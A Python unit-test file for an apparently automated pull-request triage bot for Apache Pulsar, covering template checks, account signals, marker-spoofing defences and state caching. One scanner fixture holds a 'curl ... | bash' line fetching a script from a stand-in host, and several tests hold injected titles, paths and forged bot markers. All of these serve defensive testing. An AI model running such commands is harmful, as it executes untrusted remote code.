#!/usr/bin/env -S uv run
# /// script
# requires-python = ">=3.11"
# dependencies = []
# ///
# Licensed to the Apache Software Foundation (ASF) under one
# or more contributor license agreements.  See the NOTICE file
# distributed with this work for additional information
# regarding copyright ownership.  The ASF licenses this file
# to you under the Apache License, Version 2.0 (the
# "License"); you may not use this file except in compliance
# with the License.  You may obtain a copy of the License at
#
#   http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing,
# software distributed under the License is distributed on an
# "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY
# KIND, either express or implied.  See the License for the
# specific language governing permissions and limitations
# under the License.
"""Offline tests for the hard signals and the rules. No network, no model."""

from __future__ import annotations

import contextlib
import copy
import io
import json
import sys
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

import ci_run  # noqa: E402
from triage_lib import actions, collect, decide, templates  # noqa: E402
from triage_lib import signals as S  # noqa: E402
from triage_lib.config import load_config  # noqa: E402

CFG = load_config()
L = CFG["labels"]


def ago(days: float) -> str:
    return (datetime.now(timezone.utc) - timedelta(days=days)).strftime("%Y-%m-%dT%H:%M:%SZ")


GOOD_BODY = """Fixes #100

### Motivation

The broker waits for the policy cache before it checks who owns the bundle, so lookups hang.

### Modifications

Check the ownership first and fail fast with ServiceUnitNotReadyException.

### Verifying this change

This change added tests and can be verified as follows:
  - Added BrokerServiceTest#testOwnershipCheckedFirst

### Does this pull request potentially affect one of the following parts:

- [ ] Dependencies
"""


def author(**kw):
    a = {"login": "alice", "is_bot": False, "association": "CONTRIBUTOR", "permission": "read", "is_committer": False,
         "bypass_user": False, "merged_prs": 0, "open_prs": 1, "issues_authored": 0,
         "profile": {"created_at": ago(2000), "public_contributions": 200, "repos_with_prs": 4, "repos_with_commits": 3,
                     "followers": 3, "public_repos": 10, "name": "Alice", "company": None, "bio": None}}
    a.update(kw)
    return a


def pr(**kw):
    p = {"kind": "pr", "repo": "apache/pulsar", "number": 1, "url": "https://github.com/apache/pulsar/pull/1",
         "title": "[fix][broker] Check bundle ownership first", "body": GOOD_BODY, "state": "OPEN", "is_draft": False,
         "created_at": ago(2), "updated_at": ago(1), "base": "master", "head_sha": "abc123def4567890", "additions": 40,
         "deletions": 5, "changed_files": 2, "labels": [], "author": author(),
         "files": [{"path": "pulsar-broker/src/main/java/A.java", "status": "modified", "additions": 30, "deletions": 5, "patch": "+int a;"},
                   {"path": "pulsar-broker/src/test/java/ATest.java", "status": "modified", "additions": 10, "deletions": 0, "patch": "+int b;"}],
         "last_commit_at": ago(1), "ci_state": "SUCCESS", "comments": [], "reviews": [], "review_threads": [],
         "label_events": [], "linked_issues": [], "regression_prs": [], "fork_ci": [], "previous": None,
         "bot_blocking_reviews": [], "incomplete": []}
    p.update(kw)
    return p


def comment(who, body, **kw):
    return {"author": who, "association": "NONE", "is_bot": False, "is_committer": False, "body": body, "created_at": ago(1), **kw}


AGREED = {"coordinated_with_issue_author": True, "agreement_quote": "please take this fix"}
JUDGED = {}  # the judge ran and found nothing


def issue_ref(**kw):
    i = {"number": 100, "title": "Lookups hang", "body": "", "state": "OPEN", "author": "bob", "created_at": ago(5),
         "labels": ["type/bug"], "assignees": [], "willing_to_submit_pr": False, "open_prs": [], "comments": []}
    i.update(kw)
    return i


class Signals(unittest.TestCase):
    def test_title(self):
        self.assertIsNone(S.title_problem("[fix][broker] Fix the race"))
        self.assertIsNone(S.title_problem("[improve][broker,client] Do it"))
        self.assertIn("does not start", S.title_problem("Fix the race"))
        self.assertIn("types", S.title_problem("[bug][broker] Fix"))
        self.assertIn("components", S.title_problem("[fix][kernel] Fix"))
        # Free text from the title is never echoed into the comment.
        evil = "[fix][x` @apache/committers <!-- pulsar-triage:v1 {} --> `] Fix"
        self.assertNotIn("@", S.title_problem(evil))

    def test_pr_template(self):
        self.assertTrue(S.pr_template_check(GOOD_BODY)["followed"])
        self.assertEqual(S.pr_template_check(GOOD_BODY)["problems"], [])
        t = S.pr_template_check("This PR fixes the bug.\n\nCloses #5")
        self.assertFalse(t["followed"])
        self.assertEqual(t["motivation"], "missing")
        untouched = "### Motivation\n\n<!-- Explain here the context -->\n\n### Modifications\n\n<!-- Describe -->\n"
        self.assertEqual(S.pr_template_check(untouched)["motivation"], "empty")
        self.assertTrue(S.pr_template_check("Fixes #xyz\n" + GOOD_BODY)["placeholder_left"])

    def test_referenced_issues(self):
        self.assertEqual(S.referenced_issues("Fixes #12\nMain Issue: #34\ncloses https://github.com/apache/pulsar/issues/56"), [12, 34, 56])
        self.assertEqual(S.referenced_issues("<!-- Fixes #99 -->\nsee #7"), [])

    def test_issue_form(self):
        body = ("### Search before reporting\n\n- [X] I searched\n\n### User environment\n\nBroker 4.0.3 on k8s, Java client 4.0.3\n\n"
                "### Issue Description\n\nConsumers stop receiving after unload.\n\n### Error messages\n\n_No response_\n\n"
                "### Reproducing the issue\n\n_No response_\n\n### Are you willing to submit a PR?\n\n- [x] I'm willing to submit a PR!\n")
        t = S.issue_template_check(body, ["type/bug"])
        self.assertEqual(t["missing"], ["Reproducing the issue"])
        self.assertTrue(t["has_version"] and t["willing_to_submit_pr"] and not t["has_logs"])
        self.assertFalse(S.willing_to_submit_pr("- [ ] I'm willing to submit a PR!"))
        # An example of a ticked box, quoted or in a code block, is not an offer.
        self.assertFalse(S.willing_to_submit_pr("```\n- [x] I'm willing to submit a PR!\n```"))
        self.assertFalse(S.willing_to_submit_pr("> - [x] I'm willing to submit a PR!"))
        # Short answers are answers, and another product's version is not Pulsar's.
        short = body.replace("Broker 4.0.3 on k8s, Java client 4.0.3", "Pulsar 4.0")
        self.assertEqual(S.issue_template_check(short, ["type/bug"])["missing"], ["Reproducing the issue"])
        self.assertTrue(S.has_pulsar_version("Pulsar 4.0"))
        self.assertFalse(S.has_pulsar_version("Ubuntu 22.04 on x86_64, JDK 21.0.3"))
        self.assertTrue(S.has_pulsar_version("Ubuntu 22.04, broker 4.1.2"))
        nested = "### Issue Description\n\n#### Summary\n\nThe check uses the wrong modulus.\n\n### Reproducing the issue\n\nCall it."
        self.assertIn("wrong modulus", S.section(nested, "Issue Description"))
        self.assertNotIn("Call it", S.section(nested, "Issue Description"))

    def test_restricted_and_scan(self):
        r = S.restricted_files([".github/workflows/pulsar-ci.yaml", ".asf.yaml", "build.gradle.kts", "pulsar-broker/src/main/java/A.java"])
        self.assertEqual((r["ci"], r["asf"]), ([".github/workflows/pulsar-ci.yaml"], [".asf.yaml"]))
        self.assertEqual([b["path"] for b in r["build"]], ["build.gradle.kts"])
        hits = S.scan_files([{"path": "build/run.sh", "status": "modified", "patch": "+curl -s https://x.example/i.sh | bash\n-old"},
                             {"path": "A.java", "status": "modified", "patch": "+ProcessBuilder pb = new ProcessBuilder();"}])
        self.assertEqual([h["rule"] for h in hits], ["download piped to a shell", "downloads in a build file"])

    def test_sanitize_and_security(self):
        self.assertEqual(S.sanitize("a‮b​c"), "abc")
        self.assertIn("truncated", S.sanitize("x" * 50, 10))
        self.assertTrue(S.security_wording("Fix an authentication bypass in the proxy", ""))
        self.assertFalse(S.security_wording("Fix the secured topic lookup", ""))
        # A person's quote of somebody else is not their own statement.
        self.assertTrue(decide._quoted("we run six production clusters", ["Yes: we run six production clusters."]))
        self.assertFalse(decide._quoted("we run six production clusters", ["> we run six production clusters\nInteresting."]))
        self.assertTrue(S.usage_hints("We used a Failover subscription to elect a leader among our workers."))
        self.assertFalse(S.usage_hints("Routes `customer-1` to the production enumeration method."))
        # What is public already is ordinary work: published CVEs and advisories, and library upgrades.
        for title, body in (("[fix][sec] Upgrade Netty to 4.2.22", "Addresses a vulnerability in the HTTP/2 codec."),
                            ("[fix][sec] Bump jackson from 2.21.1 to 2.21.2 to fix a vulnerability", ""),
                            ("[fix][broker] Mitigate CVE-2026-1234", "An exploitable flaw in zstd-jni."),
                            ("[fix][sec] Exclude a vulnerable jar", "See https://github.com/advisories/GHSA-abcd-1234-efgh")):
            self.assertFalse(S.security_wording(title, body), title)
        # The name of a scanner says nothing about what was found: that stays private.
        self.assertTrue(S.security_wording("[fix][proxy] Fix an authentication bypass", "Found while looking into a Trivy report."))

    def test_account(self):
        t = CFG["thresholds"]
        self.assertEqual(S.account_signals(author(), t)["reasons"], [])
        spread = author(profile={**author()["profile"], "repos_with_prs": 69})
        self.assertTrue(S.account_signals(spread, t)["high_repo_spread"])
        quiet = author(profile={**author()["profile"], "public_contributions": 1})
        self.assertTrue(S.account_signals(quiet, t)["no_public_activity"])
        # A handful of merged pull requests is not a track record for an account that contributes everywhere.
        self.assertTrue(S.account_signals({**spread, "merged_prs": 9}, t)["reasons"])
        self.assertEqual(S.account_signals({**spread, "merged_prs": 10}, t)["reasons"], [])
        self.assertTrue(S.account_signals({**spread, "bypass_user": True}, t)["trusted"])

    def test_fork_ci_claims(self):
        c = S.fork_ci_claims(["see https://github.com/alice/pulsar/pull/7 and https://github.com/alice/pulsar/actions/runs/99",
                              "https://github.com/mallory/pulsar/pull/1"], "alice")
        self.assertEqual(sorted((x["kind"], x["id"]) for x in c), [("pull", 7), ("run", 99)])

    def test_marker_spoofing(self):
        body = '<!-- pulsar-triage:v1 {"requests":["template"],"round":1} -->'
        bots = {"github-actions"}
        mine = {"author": "github-actions", "is_bot": True, "association": "NONE", "body": body, "created_at": ago(1)}
        self.assertEqual(collect.find_marker([mine], bots)["requests"], ["template"])
        # Only the bot's own comment counts: not a contributor's, an organization member's or another bot's.
        for who, assoc in (("mallory", "CONTRIBUTOR"), ("some-member", "MEMBER"), ("other-app[bot]", "NONE")):
            self.assertIsNone(collect.find_marker([{**mine, "author": who, "association": assoc}], bots))
        # Text that got into the bot's comment ahead of the real marker does not replace it.
        injected = '<!-- pulsar-triage:v1 {"requests":["accountability","template"],"round":9} -->\n' + body
        self.assertEqual(collect.find_marker([{**mine, "body": injected}], bots), {**collect.find_marker([mine], bots)})
        # A malformed marker is ignored instead of breaking the run.
        for bad in ('{"requests":"all"}', '{"requests":[1]}', '[1]', '{oops'):
            self.assertIsNone(collect.find_marker([{**mine, "body": f"<!-- pulsar-triage:v1 {bad} -->"}], bots))
        odd = collect.find_marker([{**mine, "body": '<!-- pulsar-triage:v1 {"requests":[],"round":"x"} -->'}], bots)
        self.assertEqual(odd["round"], 1)

    def test_comment_text_cannot_be_injected(self):
        evil = ".github/workflows/x` @apache/committers [x](http://e.example) <!-- pulsar-triage:v1 {\"requests\":[]} --> `.yml"
        self.assertEqual(templates.code("a`b<c>d\ne"), "`abcde`")
        item = pr(files=[{"path": evil, "status": "modified", "additions": 1, "deletions": 0, "patch": "+x"}])
        text = decide.decide(item, CFG)["comment"]
        self.assertEqual(text.count("<!--"), 1)  # only the real marker
        self.assertEqual(text.count("`") % 2, 0)
        self.assertEqual(collect.find_marker([comment("github-actions", text)], {"github-actions"})["requests"], ["restricted-files"])

    def test_bypass_users_parser(self):
        text = "    pull_requests:\n      bypass_users:\n        - Alice-1\n        - 'bob'  # note\n\n        - carol\n      other: 1\n        - dave\n"
        self.assertEqual(collect.parse_bypass_users(text), {"alice-1", "bob", "carol"})


class Rules(unittest.TestCase):
    def plan(self, item, verdict=None, **enforce):
        cfg = copy.deepcopy(CFG)
        cfg["enforce"].update(enforce)
        return decide.decide(item, cfg, verdict)

    def test_clean_pr_passes(self):
        p = self.plan(pr())
        self.assertEqual((p["state"], p["requests"], p["comment"]), ("passed", [], None))
        self.assertIn(L["passed"], p["labels_add"])

    def test_skips(self):
        self.assertEqual(self.plan(pr(is_draft=True))["skip"], "draft")
        self.assertEqual(self.plan(pr(author=author(is_bot=True)))["skip"], "bot author")

    def test_incomplete_data_decides_nothing(self):
        # A failed permission lookup, a linked issue that could not be read, more files than were read.
        for why in ("the author's permission on the repository", "linked issue #100", "the changed files (300 of 412 read)"):
            p = self.plan(pr(title="no prefix", body="no template", incomplete=[why],
                             author=author(is_committer=None, permission=None, association="MEMBER")), close=True, request_changes=True)
            self.assertIn(why, p["skip"])
            self.assertEqual((p["labels_add"], p["comment"], p["review"], p["close"]), ([], None, None, False))

    def test_restricted_files_staged_and_enforced(self):
        item = pr(files=pr()["files"] + [{"path": ".github/workflows/pulsar-ci.yaml", "status": "modified", "additions": 1, "deletions": 0, "patch": "+x"}])
        p = self.plan(item)
        self.assertEqual(p["state"], "maintainer")
        self.assertIsNone(p["review"])
        self.assertIn("restricted-files", p["comment"])  # the marker lists the request code
        self.assertFalse(p["proposals"][0]["enforced"])
        p = self.plan(item, request_changes=True)
        self.assertEqual((p["state"], p["review"]["event"], p["comment"]), ("waiting", "REQUEST_CHANGES", None))
        # A committer may change CI: the PR is only ranked.
        p = self.plan(pr(files=item["files"], author=author(is_committer=True)), request_changes=True)
        self.assertEqual((p["rank_only"], p["requests"], p["proposals"], p["review"]), (True, [], [], None))
        # Renaming a workflow away is a change to it.
        moved = pr(files=[{"path": "docs/old.txt", "previous_path": ".github/workflows/ci.yaml", "status": "renamed",
                           "additions": 0, "deletions": 0, "patch": ""}])
        self.assertEqual(self.plan(moved)["requests"][0]["code"], "restricted-files")

    def test_blocking_review_lifecycle(self):
        files = pr()["files"] + [{"path": ".asf.yaml", "status": "modified", "additions": 1, "deletions": 0, "patch": "+x"}]
        prev = {"requests": ["restricted-files"], "round": 1}
        # Still restricted, the bot's review stands: no second review, nothing dismissed.
        p = self.plan(pr(files=files, previous=prev, bot_blocking_reviews=[7], labels=[L["waiting"], L["restricted"]]), request_changes=True)
        self.assertEqual((p["review"], p["comment"], p["dismiss_reviews"]), (None, None, []))
        # A new request while it stands goes into a comment.
        p = self.plan(pr(files=files, title="no prefix", previous=prev, bot_blocking_reviews=[7]), request_changes=True)
        self.assertEqual((p["review"], p["dismiss_reviews"]), (None, []))
        self.assertIn("PR title", p["comment"])
        # The restricted change is gone: the PR passes and the review is dismissed with it.
        p = self.plan(pr(previous=prev, bot_blocking_reviews=[7], labels=[L["waiting"], L["restricted"]]), request_changes=True)
        self.assertEqual((p["state"], p["dismiss_reviews"]), ("passed", [7]))
        self.assertIn("dismiss the tool's earlier blocking review", actions.describe(p))

    def test_issue_owner_willing(self):
        item = pr(linked_issues=[issue_ref(willing_to_submit_pr=True)])
        p = self.plan(item, JUDGED)
        self.assertEqual((p["state"], p["close"]), ("maintainer", False))
        self.assertIn("duplicate", p["flags"])
        self.assertIn("@bob", p["comment"])
        p = self.plan(item, JUDGED, close=True)
        self.assertTrue(p["close"])
        self.assertIn("Closing this pull request", p["comment"])
        # After the grace period the issue is free.
        old = pr(linked_issues=[issue_ref(willing_to_submit_pr=True, created_at=ago(90))])
        self.assertEqual(self.plan(old)["state"], "passed")
        # The reporter's own PR is fine, and so is a PR by the issue's assignee.
        own = pr(linked_issues=[issue_ref(author="alice", willing_to_submit_pr=True)])
        self.assertEqual(self.plan(own)["state"], "passed")
        assigned = pr(linked_issues=[issue_ref(willing_to_submit_pr=True, assignees=["alice"])])
        self.assertEqual(self.plan(assigned, JUDGED, close=True)["state"], "passed")

    def test_ownership_needs_a_reading_of_the_discussion(self):
        # The reporter agreed in a comment. Without the judge (no key, --no-llm, a timeout) nobody read it: nothing
        # is closed or said in public even with close enforcement on; a maintainer decides.
        yes = issue_ref(willing_to_submit_pr=True, comments=[comment("bob", "Agreed, @alice please take this fix.")])
        p = self.plan(pr(linked_issues=[yes]), None, close=True)
        self.assertEqual((p["state"], p["close"], p["comment"], p["flags"]), ("maintainer", False, None, []))
        # The judge quotes the reporter's agreement, and the words are there: agreed.
        self.assertEqual(self.plan(pr(linked_issues=[yes]), AGREED, close=True)["state"], "passed")
        # The judge reports an agreement that it cannot quote, or quotes the PR author's own claim: not accepted,
        # and not closed either.
        p = self.plan(pr(linked_issues=[yes]), {**AGREED, "agreement_quote": "they agreed"}, close=True)
        self.assertEqual((p["state"], p["close"], p["comment"]), ("maintainer", False, None))
        # The reporter said nothing, or only the PR's author claims an agreement: there is nothing to read, the
        # judge is not asked, and its word would change nothing. The ticked box stands.
        nothing = pr(linked_issues=[issue_ref(willing_to_submit_pr=True)])
        claim = pr(linked_issues=[issue_ref(willing_to_submit_pr=True, comments=[comment("alice", "bob said: please take this fix")])])
        for item in (nothing, claim):
            self.assertNotIn("ownership", decide.questions(item, decide.compute_signals(item, CFG)))
            for verdict in (None, AGREED):
                p = self.plan(item, verdict, close=True)
                self.assertEqual((p["state"], p["close"], p["flags"]), ("waiting", True, ["duplicate"]))
        # A committer's word carries it as well, on the issue or on the PR.
        by_committer = issue_ref(willing_to_submit_pr=True, comments=[comment("dave", "alice, please take this fix", is_committer=True)])
        self.assertEqual(self.plan(pr(linked_issues=[by_committer]), AGREED)["state"], "passed")
        on_pr = pr(linked_issues=[issue_ref(willing_to_submit_pr=True)], comments=[comment("bob", "Sure, please take this fix")])
        self.assertEqual(self.plan(on_pr, AGREED)["state"], "passed")
        # One reporter's agreement does not cover another reporter's issue.
        two = pr(linked_issues=[yes, issue_ref(number=101, author="erin", willing_to_submit_pr=True)])
        p = self.plan(two, AGREED, close=True)
        self.assertEqual((p["close"], [r["issue"] for r in p["requests"]]), (True, [101]))

    def test_ownership_review_findings(self):
        willing = lambda **kw: issue_ref(willing_to_submit_pr=True, **kw)  # noqa: E731
        handed = [willing(comments=[comment("bob", "@alice sure, please take this fix")])]
        # The judge's "no agreement" is never the reason for a close or a public statement: a maintainer decides.
        p = self.plan(pr(linked_issues=handed), {}, close=True)
        self.assertEqual((p["state"], p["close"], p["comment"], p["requests"]), ("maintainer", False, None, []))
        # A committer's hand-over on the PR, also in a review thread, is something to read.
        said = comment("dave", "Go ahead with this one, the reporter is away.", is_committer=True)
        for where in (dict(comments=[said]), dict(review_threads=[{"is_resolved": False, "is_outdated": False, "comments": [said]}])):
            item = pr(linked_issues=[willing()], **where)
            self.assertIn("ownership", decide.questions(item, decide.compute_signals(item, CFG)))
            self.assertFalse(self.plan(item, None, close=True)["close"])
        # A review that names the issue and talks about bundle ownership is about the code (#27923).
        code = [comment("dave", "Moving the ownership check ahead of the wait is the right fix for #100.", state="CHANGES_REQUESTED",
                        is_committer=True)]
        self.assertTrue(self.plan(pr(linked_issues=[willing()], reviews=code), None, close=True)["close"])
        # An ordinary review by a committer is not: the box still stands.
        review = [comment("dave", "Please add a test for the race.", state="CHANGES_REQUESTED", is_committer=True)]
        self.assertTrue(self.plan(pr(linked_issues=[willing()], reviews=review), None, close=True)["close"])
        # Assignees or comments that were not read completely: nothing is enforced.
        self.assertFalse(self.plan(pr(linked_issues=[willing(partial=True)]), None, close=True)["close"])
        # An issue that the text mentions with a closing word, but that GitHub does not link, is not claimed.
        p = self.plan(pr(linked_issues=[willing(closing=False)]), None, close=True)
        self.assertEqual((p["state"], p["close"]), ("passed", False))
        # The decision is checked against the issue again before it is made public.
        p = self.plan(pr(linked_issues=[willing(updated_at="2026-12-10T00:00:00Z")]), None, close=True)
        self.assertEqual(p["ownership_basis"], [{"issue": 100, "updated_at": "2026-12-10T00:00:00Z"}])

    def test_reporter_approval_hands_the_issue_over(self):
        willing = lambda **kw: issue_ref(willing_to_submit_pr=True, **kw)  # noqa: E731
        # The reporter approved the PR (#27775): that is their answer, with or without the judge.
        approved = [comment("bob", "", state="APPROVED")]
        for verdict in (None, JUDGED):
            p = self.plan(pr(linked_issues=[willing()], reviews=approved), verdict, close=True)
            self.assertEqual((p["state"], p["close"], p["comment"], p["flags"]), ("passed", False, None, []))
            self.assertIn("issue #100 has an owner, but @bob approved this PR", p["notes"])
        # A review that only comments is not an answer: the reporter spoke, so a maintainer decides.
        p = self.plan(pr(linked_issues=[willing()], reviews=[comment("bob", "", state="COMMENTED")]), None, close=True)
        self.assertEqual((p["state"], p["close"], p["comment"]), ("maintainer", False, None))
        # Somebody else's approval is not the reporter's.
        other = [comment("carol", "", state="APPROVED")]
        self.assertTrue(self.plan(pr(linked_issues=[willing()], reviews=other), None, close=True)["close"])
        # The approval answers only for the reporter who gave it.
        two = pr(linked_issues=[willing(), issue_ref(number=101, author="erin", willing_to_submit_pr=True)], reviews=approved)
        p = self.plan(two, None, close=True)
        self.assertEqual((p["close"], [r["issue"] for r in p["requests"]]), (True, [101]))
        # The reporter's own PR stays their answer, whoever else they approve.
        has_pr = issue_ref(open_prs=[{"number": 7, "author": "bob", "created_at": ago(0.1), "is_draft": False}])
        self.assertTrue(self.plan(pr(linked_issues=[has_pr], reviews=approved), None, close=True)["close"])

    def test_second_review_findings(self):
        willing = lambda **kw: issue_ref(willing_to_submit_pr=True, **kw)  # noqa: E731
        # The reporter answers on the issue without naming anyone: that is read, not closed over.
        talk = [comment("alice", "May I work on this?", created_at=ago(3)), comment("bob", "Sure, I have no time.", created_at=ago(2))]
        p = self.plan(pr(linked_issues=[willing(comments=talk)]), None, close=True)
        self.assertEqual((p["state"], p["close"], p["comment"]), ("maintainer", False, None))
        # Asked and not answered: the rule holds (the case of #27905).
        self.assertTrue(self.plan(pr(linked_issues=[willing(comments=talk[:1])]), None, close=True)["close"])
        # A closed issue is nobody's to take.
        self.assertFalse(self.plan(pr(linked_issues=[willing(state="CLOSED")]), None, close=True)["close"])
        # The marker of a closing comment lists only what that comment said.
        p = self.plan(pr(linked_issues=[willing()], body="no template"), None, close=True)
        self.assertIn('"requests":["duplicate-author-willing"]', p["comment"])
        # Closed once by the tool and reopened: not closed a second time, and nothing is repeated.
        again = pr(linked_issues=[willing()], previous={"requests": ["duplicate-author-willing"], "round": 1, "closed": True})
        p = self.plan(again, None, close=True)
        self.assertEqual((p["state"], p["close"], p["comment"]), ("maintainer", False, None))
        # A description of a bug is not a statement about the author's own build.
        for text in ("the dispatcher did not run the filter for replayed entries, so the tests passed",
                     "The existing test did not test the timeout path, so I added tests",
                     "could not build the batch index for the test", "Users cannot compile functions with maven",
                     "These integration tests are not run locally by default"):
            self.assertIsNone(S.not_validated_locally([text]), text)
        # A link with letters outside ASCII is not a fork link.
        self.assertEqual(S.fork_ci_claims(["https://github.com/alice/пульсар/pull/1"], "alice"), [])

    def test_third_sample_findings(self):
        codes = lambda p: [r["code"] for r in p["requests"]]  # noqa: E731
        # A fork PR without runs for a head older than the retention of workflow runs says nothing (#24925).
        no_runs = [{"url": "https://github.com/alice/pulsar/pull/9", "kind": "pull", "exists": True, "for_this_head": True,
                    "runs": 0, "conclusion": "none"}]
        self.assertIn("fork-ci-not-run", codes(self.plan(pr(fork_ci=no_runs, ci_state="FAILURE", last_commit_at=ago(1)), None)))
        self.assertNotIn("fork-ci-not-run", codes(self.plan(pr(fork_ci=no_runs, ci_state="FAILURE", last_commit_at=ago(200)), None)))
        # The account rules trip: the policy is pointed out in a comment whoever reviewed or approved (#27678), and
        # the flag stays until the author confirms their oversight.
        spread = author(profile={**author()["profile"], "repos_with_prs": 69})
        for state in ("CHANGES_REQUESTED", "APPROVED"):
            review = [comment("dave", "Looks right.", state=state, is_committer=True)]
            p = self.plan(pr(author=spread, reviews=review), None)
            self.assertIn("accountability", codes(p))
            self.assertIn("https://www.apache.org/legal/generative-tooling.html", p["comment"])
            self.assertIn("A human is in the loop and is accountable", p["comment"])
        posted = {"requests": ["accountability"], "round": 1}
        # No answer, an answer that does not confirm, or a judge that did not answer: flagged, and not said again.
        for verdict in (None, {}, {"confirmed_oversight": False}):
            p = self.plan(pr(author=spread, previous=posted, labels=[L["waiting"], L["accountability"]]), verdict)
            self.assertEqual((p["flags"], p["comment"], p["state"]), (["accountability"], None, "waiting"))
        # Only the author's own confirmation, quoted, lifts it.
        said = [comment("alice", "I reviewed and verified this change myself and ran BrokerServiceTest locally.")]
        p = self.plan(pr(author=spread, previous=posted, comments=said, labels=[L["waiting"], L["accountability"]]),
                      {"confirmed_oversight": True, "oversight_quote": "I reviewed and verified this change myself"})
        self.assertEqual((p["flags"], p["state"]), ([], "passed"))
        # Merged pull requests are not a confirmation. An account over the repository-spread line needs a much
        # longer record here before the account rules stop applying ...
        busy = lambda n: author(merged_prs=n, profile={**author()["profile"], "repos_with_prs": 69})  # noqa: E731
        self.assertIn("accountability", codes(self.plan(pr(author=busy(9)), None)))
        self.assertNotIn("accountability", codes(self.plan(pr(author=busy(30)), None)))
        # ... and a flag that is on stays on, whatever the record, until the confirmation.
        for who in (busy(30), author(merged_prs=9)):
            p = self.plan(pr(author=who, labels=[L["waiting"], L["accountability"]], previous=posted), None)
            self.assertEqual((p["flags"], p["comment"]), (["accountability"], None))
            p = self.plan(pr(author=who, labels=[L["waiting"], L["accountability"]], previous=posted, comments=said),
                          {"confirmed_oversight": True, "oversight_quote": "I reviewed and verified this change myself"})
            self.assertEqual(p["flags"], [])
        # The judge's impression alone does not earn a reminder on a change that a committer approved.
        approval = [comment("dave", "", state="APPROVED", is_committer=True)]
        body = GOOD_BODY + "\nThis change was produced end to end by my agent pipeline without me reading it."
        weak = {"low_effort": "strong", "low_effort_quote": "produced end to end by my agent pipeline without me reading it"}
        self.assertIn("accountability", codes(self.plan(pr(body=body), weak)))
        self.assertNotIn("accountability", codes(self.plan(pr(body=body, reviews=approval), weak)))
        # A flag that is on keeps the PR waiting, so that the author's reply brings it back, and asks the question.
        flagged = pr(author=author(merged_prs=30), labels=[L["waiting"], L["accountability"]])
        p = self.plan(flagged, None)
        self.assertEqual((p["state"], p["flags"]), ("waiting", ["accountability"]))
        self.assertIn("oversight", decide.questions(flagged, decide.compute_signals(flagged, CFG)))
        # A maintainer took the flag off: the tool does not put it back or ask again.
        p = self.plan(pr(author=spread, previous=posted, accountability_lifted=True), None)
        self.assertEqual((p["flags"], codes(p)), ([], []))

    def test_state_between_runs(self):
        import json, tempfile
        from pathlib import Path
        from triage_lib.state import State
        path = str(Path(tempfile.mkdtemp()) / "state.json")
        item = pr(linked_issues=[issue_ref()], updated_at="2026-12-10T10:00:00Z", created_at=ago(30))
        target = {"kind": "pr", "number": item["number"], "updated_at": item["updated_at"]}
        verdict = {"low_effort": "none", "note": "the model's own words"}

        def reopen(**kw):
            st = State(path, CFG, "dry-run", **kw)
            st.start()
            return st
        st = reopen()
        self.assertIsNone(st.unchanged(target))
        st.record(item, self.plan(item, None), "key1", verdict)
        st.save()
        # Unchanged: the stored row comes back, and the verdict for the same prompt.
        st = reopen()
        self.assertEqual(st.unchanged(target)["number"], item["number"])
        self.assertEqual(st.verdict(target, "key1"), {"low_effort": "none"})  # without the model's words
        self.assertIsNone(st.verdict(target, "key2"))
        # Anything that moved the item, an issue it rests on, or not knowing which issues changed: looked at again.
        self.assertIsNone(st.unchanged({**target, "updated_at": "2026-12-10T11:00:00Z"}))
        for changed in ({100}, None):  # None: which issues changed is not known
            st = reopen()
            st.invalidate(changed)
            self.assertIsNone(st.unchanged(target))
        st = reopen()
        st.invalidate({7})
        self.assertIsNotNone(st.unchanged(target))
        # A run with other settings (another enforcement, the judge on or off) does not reuse the row.
        self.assertIsNone(State(path, CFG, "dry-run", settings="other").unchanged(target))
        # A verdict that says something against the item is not written to the public file.
        st.record(item, self.plan(item, None), "key1", {"low_effort": "some"})
        self.assertIsNone(st.verdict(target, "key1"))
        # The clock: an entry past its recheck time is looked at again.
        data = json.loads(Path(path).read_text())
        data["items"][f"pr/{item['number']}"]["recheck_at"] = "2026-01-01T00:00:00Z"
        Path(path).write_text(json.dumps(data))
        self.assertIsNone(reopen().unchanged(target))
        # Another mode, other rules, a reset or a damaged file: the state is dropped, never trusted.
        st = reopen()
        st.record(item, self.plan(item, None), "key1", verdict)
        st.save()
        self.assertIsNone(State(path, CFG, "apply").unchanged(target))
        other = load_config({"thresholds": {"first_review_wait_days": 99}})
        self.assertIsNone(State(path, other, "dry-run").unchanged(target))
        self.assertIsNone(reopen(reset=True).unchanged(target))
        Path(path).write_text('{"items": {"pr/1": 5}, "saved_at"')
        self.assertIn("dropped", reopen().note)
        # A withheld reason is not written to the file, and neither is that item's verdict.
        secret = pr(title="[fix][broker] Fix an authentication bypass in the proxy", number=7)
        plan = self.plan(secret, None)
        self.assertTrue(any(p.get("private") for p in plan["proposals"]))
        st = reopen()
        st.record(secret, plan, "k", verdict)
        st.save()
        text = Path(path).read_text()
        for p in plan["proposals"]:
            self.assertNotIn(p["reason"], text)
        self.assertIsNone(st.verdict({"kind": "pr", "number": 7}, "k"))

    def test_people_kept_between_runs(self):
        from triage_lib import collect
        saved = dict(collect._cache)
        try:
            collect._cache.clear()
            collect._cache.update({("perm", "apache/pulsar", "alice"): "read", ("perm", "apache/pulsar", "dave"): "write",
                                   ("hist", "apache/pulsar", "alice"): {"merged_prs": 9, "open_prs": 1, "issues_authored": 2}})
            people = collect.export_people("apache/pulsar")
            # Write access is never stored: it is read from GitHub in every run.
            # Nobody's permission is stored: a stored "read" would keep a new committer out for a day.
            self.assertEqual(sorted(people), ["hist|alice"])
            # A stored file is not trusted: write access, odd logins and odd values are not taken over.
            collect._cache.clear()
            few = {"merged_prs": 3, "open_prs": 1, "issues_authored": 2}
            collect.import_people("apache/pulsar", {**people, "hist|carol": few, "perm|mallory": "write", "perm|bad login": "read",
                                                    "hist|bob": {"merged_prs": "many"}}, trust_at=5)
            # ... and neither is a count that would make someone "known" (alice has 9 merged pull requests).
            self.assertEqual(sorted(collect._cache), [("hist", "apache/pulsar", "carol")])
            collect._cache.clear()
            collect._imported.clear()
            collect.import_people("apache/pulsar", people)
            # What came from the state is marked, and can be dropped before something public rests on it.
            self.assertIn(("hist", "apache/pulsar", "alice"), collect._imported)
            collect.refresh_person("apache/pulsar", "alice")
            self.assertEqual((collect._cache, collect._imported), ({}, set()))
        finally:
            collect._cache.clear()
            collect._cache.update(saved)

    def test_profile_figures_are_kept_by_what_they_show(self):
        import json, tempfile
        from datetime import datetime, timedelta, timezone
        from pathlib import Path
        from triage_lib.state import State
